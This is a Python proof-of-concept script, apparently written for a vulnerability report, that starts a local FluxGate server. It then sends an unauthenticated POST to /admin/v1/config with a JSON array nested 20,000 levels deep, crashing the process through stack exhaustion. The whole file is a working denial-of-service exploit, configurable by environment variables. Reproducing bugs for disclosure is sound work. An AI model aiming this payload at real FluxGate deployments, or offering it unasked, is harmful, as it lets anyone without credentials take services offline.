#!/usr/bin/env python3
"""Reproduce seq37: FluxGate unauthenticated deep-JSON stack exhaustion.

The script starts fluxgate_server, sends a benign health check, then sends a
single POST /admin/v1/config request with a deeply nested JSON array. The
server process is expected to terminate with SIGSEGV (Release) or ASan
stack-overflow (ASan build).

Usage on Linux:
    python3 poc_deep_json_admin_config.py
    FG_SERVER=/path/to/build-asan/fluxgate_server python3 poc_deep_json_admin_config.py
    FG_CONFIG=config/fluxgate.enterprise.json python3 poc_deep_json_admin_config.py
"""
import os
import socket
import subprocess
import sys
import time

SERVER = os.environ.get(
    "FG_SERVER", "/root/cnvd-work/fluxgate/build/fluxgate_server")
PORT = int(os.environ.get("FG_PORT", "18081"))
DEPTH = int(os.environ.get("FG_DEPTH", "20000"))
CWD = os.environ.get("FG_CWD", "/root/cnvd-work/fluxgate")


def wait_port(port, timeout=5.0):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=0.2):
                return True
        except OSError:
            time.sleep(0.05)
    return False


def build_request(method, path, body=b"", extra_headers=None):
    headers = [
        f"{method} {path} HTTP/1.1",
        f"Host: 127.0.0.1:{PORT}",
        f"Content-Length: {len(body)}",
        "Connection: close",
    ]
    if extra_headers:
        headers.extend(extra_headers)
    return ("\r\n".join(headers) + "\r\n\r\n").encode() + body


def send_request(payload, timeout=15.0):
    with socket.create_connection(("127.0.0.1", PORT), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(payload)
        sock.shutdown(socket.SHUT_WR)
        chunks = []
        try:
            while True:
                data = sock.recv(65536)
                if not data:
                    break
                chunks.append(data)
        except OSError:
            pass
    return b"".join(chunks)


def main():
    cmd = [SERVER, "--port", str(PORT), "--backends", "127.0.0.1:9001"]
    if os.environ.get("FG_CONFIG"):
        cmd.extend(["--config", os.environ["FG_CONFIG"]])

    log_path = f"/tmp/fluxgate-deep-json-{DEPTH}.log"
    with open(log_path, "wb") as log:
        proc = subprocess.Popen(cmd, stdout=log, stderr=subprocess.STDOUT, cwd=CWD)
        try:
            if not wait_port(PORT):
                print(f"server failed to start; see {log_path}")
                return 2
            health = send_request(build_request("GET", "/healthz"), timeout=5.0)
            if b"200 OK" not in health:
                print(f"health check failed: {health[:200]!r}")
                return 3

            body = b"[" * DEPTH + b"0" + b"]" * DEPTH
            payload = build_request(
                "POST", "/admin/v1/config", body,
                ["Content-Type: application/json"])
            response = send_request(payload)
            time.sleep(1.0)
            rc = proc.poll()
            print({
                "depth": DEPTH,
                "body_bytes": len(body),
                "response_head": response[:160].decode("utf-8", "replace"),
                "server_returncode": rc,
                "server_log": log_path,
            })
            return 0 if rc is not None and rc < 0 else 1
        finally:
            if proc.poll() is None:
                proc.terminate()
                try:
                    proc.wait(timeout=3)
                except subprocess.TimeoutExpired:
                    proc.kill()
                    proc.wait(timeout=3)


if __name__ == "__main__":
    sys.exit(main())
